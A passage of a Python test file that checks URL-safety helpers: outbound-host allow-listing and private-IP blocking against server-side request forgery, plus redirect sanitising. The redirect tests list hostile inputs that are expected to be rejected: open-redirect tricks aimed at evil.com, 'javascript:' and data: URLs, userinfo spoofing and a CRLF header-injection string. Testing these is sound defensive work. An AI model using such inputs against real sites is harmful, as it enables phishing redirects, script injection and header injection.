    assert url.safe_outbound("https://a.partner.com/", allow_hosts=[".partner.com"], resolver=PUBLIC)
    for h in ("https://partner.com.evil.com/", "https://evilpartner.com/"):
        with pytest.raises(url.UnsafeUrl):
            url.safe_outbound(h, allow_hosts=[".partner.com"], resolver=PUBLIC)
    assert url.safe_outbound("https://93.184.216.34/")["ips"] == ["93.184.216.34"]  # public literal: no DNS needed


def test_is_public_ip():
    assert url.is_public_ip("8.8.8.8") and url.is_public_ip("2606:4700:4700::1111")
    for ip in ("10.1.1.1", "127.0.0.1", "::1", "169.254.1.1", "192.0.2.1", "not-an-ip", "::ffff:10.0.0.1"):
        assert url.is_public_ip(ip) is False


@pytest.mark.parametrize("target,expect", [
    ("/dashboard", "/dashboard"), ("/a/b?x=1#f", "/a/b?x=1#f"),
    ("https://app.example.com/home", "https://app.example.com/home"),
    ("https://shop.example.com/x", "https://shop.example.com/x"),
    ("//evil.com", "/"), ("///evil.com", "/"), ("/\\evil.com", "/"), ("\\\\evil.com", "/"), ("/\t/evil.com", "/"),
    ("https://evil.com/", "/"), ("https://app.example.com.evil.com/", "/"), ("https://evilexample.com/", "/"),
    ("http://app.example.com/", "/"), ("javascript:alert(1)", "/"), ("data:text/html,x", "/"),
    ("https://user@app.example.com/", "/"), ("https://app.example.com@evil.com/", "/"),
    ("/ok\r\nLocation: https://evil.com", "/"), ("", "/"), (None, "/"), ("evil.com", "/"),
])
def test_safe_redirect(target, expect):
    assert url.safe_redirect(target, ["app.example.com", ".example.com"]) == expect


def test_safe_redirect_default_and_no_allowed_hosts():
    assert url.safe_redirect("https://x.com/", [], default="/home") == "/home"
    assert url.safe_redirect("/ok", None) == "/ok"
